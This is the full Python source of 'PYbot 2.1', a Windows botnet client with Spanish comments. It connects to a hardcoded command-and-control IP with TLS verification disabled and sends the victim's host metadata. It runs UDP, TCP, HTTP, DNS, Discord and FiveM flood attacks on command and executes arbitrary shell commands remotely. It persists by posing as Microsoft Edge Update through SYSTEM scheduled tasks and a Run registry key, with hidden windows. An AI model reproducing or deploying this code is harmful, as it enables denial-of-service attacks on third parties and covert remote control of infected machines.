#!/usr/bin/env python3
"""PYbot 2.1 - bot Windows, flota propia."""
import socket, ssl, threading, time, random, os, sys, json, base64, subprocess, ctypes, shutil, struct, ipaddress

# ============ CONFIG ============
C2_HOST      = "143.20.99.154"
C2_PORT      = 9000
TLS          = True
MAX_THREADS  = 64
DEFAULT_SIZE = 1200
TOKEN_FILE   = "c2.token"
BURST        = 64
# ================================

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
NOWIN = 0x08000000
ATTACKS, ALOCK, COUNT = {}, threading.Lock(), 0
_LOCK_SOCK = None
LAST_OK = time.time()

def load_token():
    t = os.environ.get("PYBOT_TOKEN")
    if t:
        return t.strip()
    if os.path.exists(TOKEN_FILE):
        t = open(TOKEN_FILE).read().strip()
        if t:
            return t
    return "pon-aqui-el-token-que-imprime-el-cnc"

TOKEN = load_token()

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{v}.0) Gecko/20100101 Firefox/{v}.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36 Edg/{v}.0.0.0",
]

PATHS = ["", "api", "api/v1", "assets", "static/js/app.js", "static/css/main.css",
         "cdn-cgi/trace", "index.html", "robots.txt", "favicon.ico", "search?q=test"]

DNS_POOL = ["google.com", "cloudflare.com", "discord.com", "facebook.com", "amazon.com",
            "microsoft.com", "akamai.net", "twitch.tv", "steampowered.com", "github.com",
            "youtube.com", "netflix.com", "roblox.com", "epicgames.com", "xboxlive.com"]

def meta():
    import platform
    return {"host": socket.gethostname(), "user": os.environ.get("USERNAME", "?"),
            "os": platform.platform(), "arch": platform.machine(), "pid": os.getpid()}

def b64o(o): return base64.b64encode(json.dumps(o).encode()).decode()
def b64d(s): return json.loads(base64.b64decode(s))

def is_ip(h):
    try:
        ipaddress.ip_address(h)
        return True
    except ValueError:
        return False

def ua():
    return random.choice(UAS).replace("{v}", str(random.randint(120, 131)))

# ---------- vectores ----------
def a_udp(a, ev, end):
    host, port, size = a["h"], a["p"], a["s"]
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass
    fixed = port != 0
    if fixed:
        try:
            s.connect((host, port))
        except Exception:
            fixed = False
    pkt = os.urandom(size)
    while time.time() < end and not ev.is_set():
        try:
            if fixed:
                for _ in range(BURST):
                    s.send(pkt)
            else:
                for _ in range(BURST):
                    s.sendto(pkt, (host, random.randint(1024, 65535)))
        except Exception:
            time.sleep(0.001)
    s.close()

def a_tcp(a, ev, end):
    host, port, size = a["h"], a["p"], a["s"]
    pkt = os.urandom(size)
    while time.time() < end and not ev.is_set():
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("hh", 1, 0))
        except Exception:
            pass
        s.settimeout(3)
        try:
            s.connect((host, port))
            s.send(pkt)
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass

def _req(host):
    return (f"GET /{random.choice(PATHS)}?{random.randint(0, 2**31 - 1)} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {ua()}\r\n"
            "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
            "Accept-Language: en-US,en;q=0.9\r\n"
            "Accept-Encoding: gzip, deflate, br\r\n"
            "Cache-Control: no-cache\r\n"
            "Connection: keep-alive\r\n\r\n").encode()

def a_http(a, ev, end):
    host, port = a["h"], a["p"] or 443
    tls = port in (443, 8443)
    while time.time() < end and not ev.is_set():
        s = None
        try:
            raw = socket.socket()
            raw.settimeout(4)
            s = CTX.wrap_socket(raw, server_hostname=host) if tls else raw
            s.connect((host, port))
            for _ in range(32):
                s.sendall(_req(host))
                if ev.is_set() or time.time() >= end:
                    break
        except Exception:
            time.sleep(0.02)
        finally:
            try:
                if s:
                    s.close()
            except Exception:
                pass

def dns_query(name):
    tid = random.randint(0, 0xFFFF)
    body = b""
    for lbl in name.split("."):
        body += bytes([len(lbl)]) + lbl.encode()
    body += b"\x00" + struct.pack(">HH", 1, 1)
    return struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0) + body

DNS_PKT = [dns_query(d) for d in DNS_POOL]

def a_dns(a, ev, end):
    host, port = a["h"], a["p"] or 53
    own = dns_query(host) if not is_ip(host) else None
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass
    while time.time() < end and not ev.is_set():
        try:
            s.sendto(own or random.choice(DNS_PKT), (host, port))
        except Exception:
            pass
    s.close()

def a_discord(a, ev, end):
    host, port = a["h"], a["p"] or 50000
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while time.time() < end and not ev.is_set():
        try:
            pkt = struct.pack(">HHI", 0x0001, 0x0046, random.randint(1, 2**31 - 1)) + os.urandom(66)
            for _ in range(16):
                s.sendto(pkt, (host, port))
        except Exception:
            pass
    s.close()

def a_fivem(a, ev, end):
    host, port = a["h"], a["p"] or 30120
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass
    raw = os.urandom(a["s"])
    while time.time() < end and not ev.is_set():
        try:
            for _ in range(BURST):
                if random.random() < 0.5:
                    s.sendto(b"\xff\xff\xff\xffgetinfo " + str(random.randint(0, 2**31 - 1)).encode(), (host, port))
                else:
                    s.sendto(raw, (host, port))
        except Exception:
            pass
    s.close()

VECTORS = {
    "udp": a_udp, "udp-bypass": a_udp, "udp-big": a_udp, "udp-options": a_udp,
    "tcp": a_tcp, "tcp-bypass": a_tcp, "tcp-options": a_tcp,
    "http-smart": a_http, "http-browser": a_http,
    "dns": a_dns, "discord": a_discord, "fivem": a_fivem,
}

def norm_args(raw):
    if isinstance(raw, dict):
        a = dict(raw)
    else:
        a = {"h": raw[0], "p": raw[1] if len(raw) > 1 else 0,
             "s": raw[2] if len(raw) > 2 else DEFAULT_SIZE,
             "d": raw[3] if len(raw) > 3 else 60}
    a["p"] = int(a.get("p") or 0)
    a["s"] = int(a.get("s") or DEFAULT_SIZE)
    a["d"] = max(1, int(a.get("d") or 60))
    return a

def run_atk(sock, aid, method, raw, threads, send):
    global COUNT
    fn = VECTORS.get(method)
    if not fn:
        send(f"ERR vector {method}")
        return
    args = norm_args(raw)
    end = time.time() + args["d"]
    ev = threading.Event()
    with ALOCK:
        ATTACKS[aid] = ev
    def wrap():
        global COUNT
        with ALOCK:
            COUNT += 1
        try:
            fn(args, ev, end)
        finally:
            with ALOCK:
                COUNT -= 1
    n = min(threads, MAX_THREADS)
    for _ in range(n):
        threading.Thread(target=wrap, daemon=True).start()
    threading.Timer(args["d"] + 1, lambda: ATTACKS.pop(aid, None)).start()
    send(f"ACK {aid} {n}")

# ---------- persistencia ----------
def self_path():
    return os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__)

def install_dir():
    for base in (os.environ.get("PROGRAMDATA"), os.environ.get("LOCALAPPDATA")):
        if not base:
            continue
        p = os.path.join(base, "Microsoft", "EdgeUpdate")
        try:
            os.makedirs(p, exist_ok=True)
            return p
        except Exception:
            continue
    return os.getcwd()

def runner(dest):
    if getattr(sys, "frozen", False):
        return f'"{dest}"'
    pyw = sys.executable.replace("python.exe", "pythonw.exe")
    if not os.path.exists(pyw):
        pyw = sys.executable
    return f'"{pyw}" "{dest}"'

def install():
    base = install_dir()
    name = "msedgeupd.exe" if getattr(sys, "frozen", False) else "msedgeupd.py"
    dest = os.path.join(base, name)
    if self_path().lower() != dest.lower():
        shutil.copy2(self_path(), dest)
    if os.path.exists(TOKEN_FILE):
        try:
            shutil.copy2(TOKEN_FILE, os.path.join(base, TOKEN_FILE))
        except Exception:
            pass
    cmd = runner(dest)
    for args in (
        f'/create /tn "MicrosoftEdgeUpdateTaskMachineUA2" /tr "{cmd}" /sc onstart /ru SYSTEM /rl highest /f',
        f'/create /tn "MicrosoftEdgeUpdateTaskMachineUA3" /tr "{cmd}" /sc minute /mo 5 /ru SYSTEM /rl highest /f',
    ):
        subprocess.run("schtasks " + args, shell=True, creationflags=NOWIN, capture_output=True)
    subprocess.run('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
                   f'/v EdgeUpdate /d "{cmd}" /f', shell=True, creationflags=NOWIN, capture_output=True)
    return dest

def single_instance():
    global _LOCK_SOCK
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(("127.0.0.1", 47821))
    except OSError:
        sys.exit(0)
    _LOCK_SOCK = s

def watchdog():
    while True:
        time.sleep(60)
        if time.time() - LAST_OK > 900:
            os._exit(0)

# ---------- protocolo ----------
def serve(sock):
    buf = b""
    def send(t):
        try:
            sock.sendall((t + "\n").encode())
        except Exception:
            pass
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            return
        buf += chunk
        while b"\n" in buf:
            line, buf = buf.split(b"\n", 1)
            t = line.decode("utf-8", "replace").strip()
            try:
                if t == "PING":
                    send("PONG")
                elif t.startswith("ATK "):
                    _, aid, method, payload, th = t.split(" ", 4)
                    run_atk(sock, aid, method.lower(), b64d(payload), int(th), send)
                elif t.startswith("STOP "):
                    ev = ATTACKS.get(t.split(" ")[1])
                    if ev:
                        ev.set()
                elif t.startswith("EXEC "):
                    cmd = b64d(t[5:])["cmd"]
                    def go():
                        try:
                            p = subprocess.run(cmd, shell=True, capture_output=True,
                                               timeout=300, creationflags=NOWIN)
                            o = (p.stdout or b"") + (p.stderr or b"")
                            send("OUT " + base64.b64encode(o[:30000]).decode())
                        except Exception as e:
                            send("ERR " + str(e)[:120])
                    threading.Thread(target=go, daemon=True).start()
                elif t == "RELOAD":
                    return
            except Exception as e:
                send("ERR " + str(e)[:120])

def main():
    global LAST_OK
    single_instance()
    if "--install" in sys.argv:
        d = install()
        if os.path.abspath(sys.argv[0]).lower() != d.lower():
            subprocess.Popen(runner(d), shell=True, creationflags=NOWIN)
            sys.exit(0)
    threading.Thread(target=watchdog, daemon=True).start()
    backoff = 5
    while True:
        s = None
        try:
            raw = socket.socket()
            raw.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            s = CTX.wrap_socket(raw, server_hostname=C2_HOST) if TLS else raw
            s.settimeout(20)
            s.connect((C2_HOST, C2_PORT))
            if s.recv(64).decode().strip() != "PYBOT/2":
                raise OSError
            s.sendall(f"HELLO {TOKEN}\n".encode())
            if s.recv(16).decode().strip() != "OK":
                raise OSError("token")
            s.sendall(b"META " + b64o(meta()).encode() + b"\n")
            s.settimeout(None)
            backoff = 5
            LAST_OK = time.time()
            serve(s)
        except Exception:
            pass
        try:
            if s:
                s.close()
        except Exception:
            pass
        time.sleep(backoff + random.randint(0, 6))
        backoff = min(backoff * 2, 60)

if __name__ == "__main__":
    try:
        main()
    except Exception:
        pass